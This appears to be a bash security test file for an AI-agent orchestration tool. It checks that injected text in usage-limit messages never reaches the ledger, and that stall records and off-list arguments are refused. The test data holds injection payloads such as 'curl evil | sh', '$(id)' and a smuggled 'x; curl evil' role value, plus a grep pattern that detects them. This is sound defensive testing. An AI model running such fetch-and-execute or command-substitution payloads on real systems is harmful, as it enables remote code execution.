# shellcheck shell=bash
# shellcheck disable=SC2016,SC2154  # jq programs and sed scripts are single-quoted on purpose; the lim_ names are smoke-usage-limit.sh's
#
# usage-limit-stall (HEF-70) security checks, part 29s: no text of the limit's message reaches the person but a reset
# time (NR-001), nobody but the launcher records the stall or takes an attempt back (NR-002), a person's block stays
# (NR-003), and every argument outside its closed list is refused with the entry unchanged.
#
# SOURCED by tests/smoke.sh right after tests/smoke-usage-limit.sh, whose fixture it uses and removes.

if ! declare -F lim_entry lim_result lim_sl lim_l lim_ll lim_mut lim_is lim_err1 lim_red ok bad head_ >/dev/null || [ -z "${lim_t:-}" ]; then
  if declare -F bad >/dev/null; then bad "tests/smoke-usage-limit-security.sh: source it right after tests/smoke-usage-limit.sh (needs its lim_ fixture)"
  else echo "tests/smoke-usage-limit-security.sh: source it from tests/smoke.sh" >&2; fi
  # shellcheck disable=SC2317  # reached when the file is executed instead of sourced
  return 0 2>/dev/null || exit 1
fi

lim_refused() { # <label> <text the refusal names> <l|ll> <ledger args…> — refused, and the entry byte for byte as it was
  local l="$1" need="$2" how="$3" o rc=0 was; shift 3; was="$(cksum < "$lim_e")"
  o="$("lim_$how" "$@")" || rc=$?
  { [ "$rc" != 0 ] && grep -qF -- "$need" <<<"$o"; } || lim_red "$l must be refused, naming '$need' — got rc $rc: $(head -c 300 <<<"$o")"
  [ "$(cksum < "$lim_e")" = "$was" ] || lim_red "$l must leave the entry unchanged"
}
lim_w1() { lim_env env HEFESTO_WORKER=1 HEFESTO_LAUNCHER=1 bash -c 'cd "$1" && shift && bash "$@" 2>&1' _ "$lim_w" "$(lim_hooks)/ledger.sh" "$@"; }        # inside a worker that typed the marker
lim_ses() { (cd "$lim_w" && lim_env env HEFESTO_LAUNCHER=1 CLAUDE_CODE_SESSION_ID=lim-ses-0001 bash "$(lim_hooks)/ledger.sh" "$@" 2>&1); }   # a session that typed it
LIM_BLOCK=(block HEF-1 --kind stall --cause usage-limit)

# --- NR-001: the message's own words ------------------------------------------------------------------------------------
# usage-limit-stall/NR-001 usage-limit-stall/FR-004
head_ "usage limit security: of the limit's message only a reset time reaches the ledger or the person (usage-limit-stall NR-001, FR-004)"
x_fail=0
lim_clean() { # <label> <the reset time expected, or ""> — nothing of the planted text in the entry or the launcher's output
  local w='has("resets") | not'; [ -z "$2" ] || w='.resets == "'"$2"'"'
  lim_is "$1: the stall holds only a time, or none (usage-limit-stall/NR-001)" '.blocked_on | .cause == "usage-limit" and ('"$w"')'
  ! grep -qE 'curl|id\)|run this|evil' "$lim_e" "$lim_t/err" "$lim_t/out" || lim_red "$1: the planted text got through (usage-limit-stall/NR-001) — $(jq -c .blocked_on "$lim_e") $(head -c 300 "$lim_t/err")"
}
lim_inject_launch() {
  local m want
  while IFS='~' read -r m want; do
    lim_entry implement; lim_result "$(printf '%b' "$m")"; lim_sl implement HEF-1; lim_clean "'$m'" "$want"
  done <<'EOF'
limit · resets 3pm; curl x | sh~
limit · resets $(id)~
limit · resets 3pm (run this/now)~
limit · resets 3pm (Run_curl/Now)~
limit · resets 3pm. Now curl evil | sh~3pm
limit · resets 3pm\ncurl evil | sh~3pm
curl evil | sh~
EOF
}
lim_inject_block() { # the ledger checks the value again: a caller's --resets is dropped whole when it does not fit
  local v; : > "$lim_t/err"; : > "$lim_t/out"
  for v in '3pm; curl x | sh' '$(id)' '3pm (run this/now)' $'3pm\ncurl evil' $'curl evil\n3pm'; do
    lim_entry implement; lim_ll "${LIM_BLOCK[@]}" --tier opus --role implement --resets "$v" >/dev/null; lim_clean "block --resets '$v'" ""
  done
  lim_entry implement; lim_ll "${LIM_BLOCK[@]}" --tier opus --role implement --resets 'Dec 28, 9am (UTC)' >/dev/null; lim_clean "block --resets with a time" "Dec 28, 9am (UTC)"
}
lim_inject_launch; lim_inject_block
mut_run hooks/launch-item.sh "NR-001 the whole message passed as the reset time" lim_mut launch-item.sh 's/^  resets="\$(forge_limit_resets .*$/  resets="$(jq -r .result "$OUT")"/' lim_inject_launch
mut_run hooks/ledger.sh "NR-001 --resets not checked by the ledger" lim_mut ledger.sh 's/forge_limit_reset_ok "\$RESETS" || RESETS=""/true/' lim_inject_block
[ "$x_fail" -eq 0 ] && ok "a command, a substitution, a sentence in parentheses and a second line never pass the launcher or a direct block --resets: the reason holds a time or none (usage-limit-stall/NR-001, FR-004)"

# --- NR-002: only the launcher ------------------------------------------------------------------------------------------
# usage-limit-stall/NR-002 usage-limit-stall/FR-005
head_ "usage limit security: only the launcher records the stall or takes an attempt back, for a claim it still holds (usage-limit-stall NR-002, FR-005)"
x_fail=0
lim_who_blocks() {
  lim_entry implement
  lim_refused "block --cause usage-limit from a terminal" "the launcher's own record" l "${LIM_BLOCK[@]}" --tier opus --role implement
  lim_refused "block --cause usage-limit from a session with the marker" "the launcher's own record" ses "${LIM_BLOCK[@]}" --tier opus --role implement
  lim_refused "block --cause usage-limit from a worker with the marker" "never from inside a launched worker" w1 "${LIM_BLOCK[@]}" --tier opus --role implement
}
lim_who_runs() {
  lim_entry implement '.attempts = 1 | .owner = {session_name: "s", role: "implement", pid: 4242}'
  local a=(run HEF-1 --role implement --exit 1 --usd 0 --pid 4242 --limit)
  lim_refused "run --limit from a terminal" "only session-launch.sh calls it" l "${a[@]}"
  lim_refused "run --limit from a session with the marker" "only session-launch.sh calls it" ses "${a[@]}"
  lim_refused "run --limit from a worker with the marker" "never from inside a launched worker" w1 "${a[@]}"
}
lim_outcome_cause() { # a worker cannot claim a limit through its outcome
  lim_cfg '.orchestrate.lane_mode = "interactive"'; lim_entry implement
  lim_sl implement HEF-1 --prepare --lane lim-build; local was; was="$(cksum < "$lim_e")"
  printf '{"summary":"s","route":"fix","outcome":"blocked","infra_cause":"usage-limit"}\n' > "$lim_t/oc.json"
  lim_sl implement HEF-1 --finish --lane lim-build --outcome-file "$lim_t/oc.json"; lim_cfg
  lim_err1 "an outcome with infra_cause usage-limit does not fit the schema (usage-limit-stall/NR-002)" "does not fit the implement schema"
  [ "$(cksum < "$lim_e")" = "$was" ] || lim_red "the refused outcome leaves the entry unchanged (usage-limit-stall/NR-002)"
}
lim_during() { printf 'jq %q "%s" > "%s" && mv "%s" "%s"\n' "$1" "$lim_e" "$lim_t/e.tmp" "$lim_t/e.tmp" "$lim_e" > "$lim_t/during.sh"; }   # <jq filter>: what happens to the entry during the run
lim_lost() { # <label> <role> <count path> — a count that is no longer this claim's stays
  lim_entry "$2"; lim_result "$LIM_MSG"; lim_sl "$2" HEF-1; rm -f "$lim_t/during.sh"
  lim_is "$1: the count is not lowered (usage-limit-stall/FR-005 usage-limit-stall/NR-002)" "$3 == 1 and .runs[-1].limit == true"
}
lim_released() {
  lim_during '.owner = null | .attempts = 1'; lim_lost "the claim released by a person" implement .attempts
  lim_during '.owner = null | .role_attempts.verify = 1'; lim_lost "the claim released by a person" verify .role_attempts.verify
}
lim_reaped() { lim_during '.runs += [{kind: "reaped", role: .owner.role, usd: 0}] | .owner = null'; lim_lost "the claim freed by the reaper" implement .attempts; }
lim_retaken() { lim_during '.owner.pid = 1'; lim_lost "the claim held by another launcher" implement .attempts; }
lim_other_role() { lim_during '.owner.role = "plan"'; lim_lost "the claim held for another stage" implement .attempts; }
lim_who_blocks; lim_who_runs; lim_outcome_cause; lim_released; lim_reaped; lim_retaken; lim_other_role
mut_run hooks/ledger.sh "NR-002 the cause open to every caller" lim_mut ledger.sh '/am_is_launcher || die "ledger block/s/am_is_launcher || die/true || die/' lim_who_blocks
mut_run hooks/ledger.sh "NR-002 the cause open to a worker" lim_mut ledger.sh 's/am_not_worker "block \$ID --cause usage-limit"/true/' lim_who_blocks
mut_run hooks/ledger.sh "FR-005 a free entry counted as this claim" lim_mut ledger.sh 's/(\.owner != null and .*) as \$held/$mine as $held/' lim_released
mut_run hooks/ledger.sh "FR-005 another launcher's claim counted as this one" lim_mut ledger.sh 's/and (\.owner\.pid | tostring) == \$p and \.owner\.role == \$r/and .owner.role == $r/' lim_retaken
mut_run hooks/ledger.sh "FR-005 a claim for another stage counted as this one" lim_mut ledger.sh 's/ and \.owner\.role == \$r) as \$held/) as $held/' lim_other_role
[ "$x_fail" -eq 0 ] && ok "block --cause usage-limit and run --limit are refused from a terminal, a session and a worker, and in a worker's outcome; a claim released, reaped or taken over during the run keeps its count (usage-limit-stall/NR-002, FR-005)"

# --- NR-003: a person's block -------------------------------------------------------------------------------------------
# usage-limit-stall/NR-003 usage-limit-stall/FR-002
head_ "usage limit security: a limit never replaces a block that is there (usage-limit-stall NR-003, FR-002)"
x_fail=0
lim_kept() { # the deploy pass, the one launch over a person's wait
  local b='{kind: "human:merge", since: "2026-12-01T00:00:00Z", question_path: null}'
  lim_entry deploy ".blocked_on = $b"; lim_result "$LIM_MSG"; lim_sl deploy HEF-1
  lim_is "a deploy pass at human:merge keeps the block as it is (usage-limit-stall/NR-003)" ".blocked_on == $b and .runs[-1].limit == true and .runs[-1].tier == \"haiku\""
  lim_err1 "the launcher still names the limit, and the block that stands (usage-limit-stall/FR-002)" "session-launch deploy HEF-1: a usage limit stopped the run on the haiku tier — not recorded as a stall: the entry stays blocked on human:merge"
}
lim_kept
mut_run hooks/ledger.sh "NR-003 the block that is there replaced" lim_mut ledger.sh 's/if \$c == "usage-limit" and \.blocked_on != null then \. else/if false then . else/' lim_kept
[ "$x_fail" -eq 0 ] && ok "a limit on a deploy pass at human:merge: the block is unchanged, the run is marked, the message names both (usage-limit-stall/NR-003, FR-002)"

# --- the refused arguments ------------------------------------------------------------------------------------------------
# usage-limit-stall/FR-002 usage-limit-stall/FR-009 usage-limit-stall/FR-010
head_ "usage limit security: every argument outside its closed list is refused, the entry unchanged (usage-limit-stall FR-002, FR-009, FR-010)"
x_fail=0
lim_args_required() {
  lim_entry implement
  lim_refused "the cause without --tier" "needs --tier and --role (got tier 'none', role 'implement')" ll "${LIM_BLOCK[@]}" --role implement
  lim_refused "the cause without --role" "needs --tier and --role (got tier 'opus', role 'none')" ll "${LIM_BLOCK[@]}" --tier opus
}
lim_args_lists() {
  lim_entry implement
  lim_refused "an off-list --tier" "haiku, sonnet, opus or fable" ll "${LIM_BLOCK[@]}" --tier claude-opus-5 --role implement
  lim_refused "an off-list --role" "plan, implement, verify or deploy" ll "${LIM_BLOCK[@]}" --tier opus --role 'x; curl evil'
}
lim_args_only() {
  local a; lim_entry implement
  for a in "--tier opus" "--role implement" "--resets 3pm"; do
    # shellcheck disable=SC2086  # an option and its value, two words on purpose
    { lim_refused "$a with another cause" "--cause usage-limit only" ll block HEF-1 --kind stall --cause push-refused $a
      lim_refused "$a with a plain stall" "--cause usage-limit only" ll block HEF-1 --kind stall $a
      lim_refused "$a with another kind" "--cause usage-limit only" ll block HEF-1 --kind ci $a; }
  done
  lim_refused "the cause with another kind" "--kind stall only" ll block HEF-1 --kind ci --cause usage-limit --tier opus --role implement
}
lim_tier_run() { lim_entry implement; lim_refused "run --tier off the list" "--tier must be" ll run HEF-1 --role implement --exit 0 --usd 0 --tier claude-opus-5; }
lim_tier_reviewer() { lim_entry implement; lim_refused "run --reviewer-tier off the list" "--reviewer-tier must be" ll run HEF-1 --role implement --exit 0 --usd 0 --reviewer-tier best; }
lim_tier_verdict() { lim_entry verify; lim_refused "verdict --tier off the list" "--tier must be" l verdict HEF-1 --gate review --verdict PASS --by r --tier best; }
lim_tier_finish() { # a lane's outcome
  lim_cfg '.orchestrate.lane_mode = "interactive"'; lim_entry verify; lim_sl verify HEF-1 --prepare --lane lim-build
  local was; was="$(cksum < "$lim_e")"; jq -c '.reviewer_tier = "best"' <<<"$LIM_PASS" > "$lim_t/oc.json"
  lim_sl verify HEF-1 --finish --lane lim-build --outcome-file "$lim_t/oc.json"; lim_cfg
  lim_err1 "an off-list reviewer_tier does not fit the schema (usage-limit-stall/FR-009)" "does not fit the verify schema"
  [ "$(cksum < "$lim_e")" = "$was" ] || lim_red "the refused outcome leaves the entry unchanged (usage-limit-stall/FR-009)"
}
lim_args_required; lim_args_lists; lim_args_only; lim_tier_run; lim_tier_reviewer; lim_tier_verdict; lim_tier_finish
mut_run hooks/forge-lib.sh "FR-002 a missing tier or role accepted" lim_mut forge-lib.sh '/^forge_limit_args_ok/,/^}/s/^  \[ -n "\$2" \] && \[ -n "\$3" \] ||/  true ||/' lim_args_required
mut_run hooks/forge-lib.sh "FR-002 any tier accepted" lim_mut forge-lib.sh '/^forge_limit_args_ok/,/^}/s/^  forge_tier_ok "\$2" ||/  true ||/' lim_args_lists
mut_run hooks/forge-lib.sh "FR-002 any role accepted" lim_mut forge-lib.sh '/^forge_limit_args_ok/,/^}/s/^  case "\$3" in plan|implement|verify|deploy) ;; \*)/  case "$3" in *) ;; no)/' lim_args_lists
mut_run hooks/forge-lib.sh "FR-002 the arguments accepted with another cause" lim_mut forge-lib.sh '/^forge_limit_args_ok/,/^}/s/\[ -z "\$2\$3\$4" \] ||/true ||/' lim_args_only
mut_run hooks/ledger.sh "FR-010 any tier accepted on a run" lim_mut ledger.sh 's/forge_tier_ok "\$RTIER" ||/true ||/' lim_tier_run
mut_run hooks/ledger.sh "FR-009 any fallback accepted on a run" lim_mut ledger.sh 's/forge_tier_ok "\$RVTIER" ||/true ||/' lim_tier_reviewer
mut_run hooks/ledger.sh "FR-010 any tier accepted on a verdict" lim_mut ledger.sh 's/forge_tier_ok "\$VTIER" ||/true ||/' lim_tier_verdict
mut_run hooks/session-launch.sh "FR-009 any text accepted as reviewer_tier" lim_mut session-launch.sh '/"verdicts":{"type":"array"/s/"reviewer_tier":{"enum":\[[^]]*\]}/"reviewer_tier":{}/' lim_tier_finish
[ "$x_fail" -eq 0 ] && ok "the cause without its tier or role, an off-list tier or role, the limit's arguments elsewhere, an off-list tier on a run, a fallback, a verdict or in a lane's outcome: refused, the entry unchanged (usage-limit-stall/FR-002, FR-009, FR-010)"
rm -rf -- "${lim_t:?}"
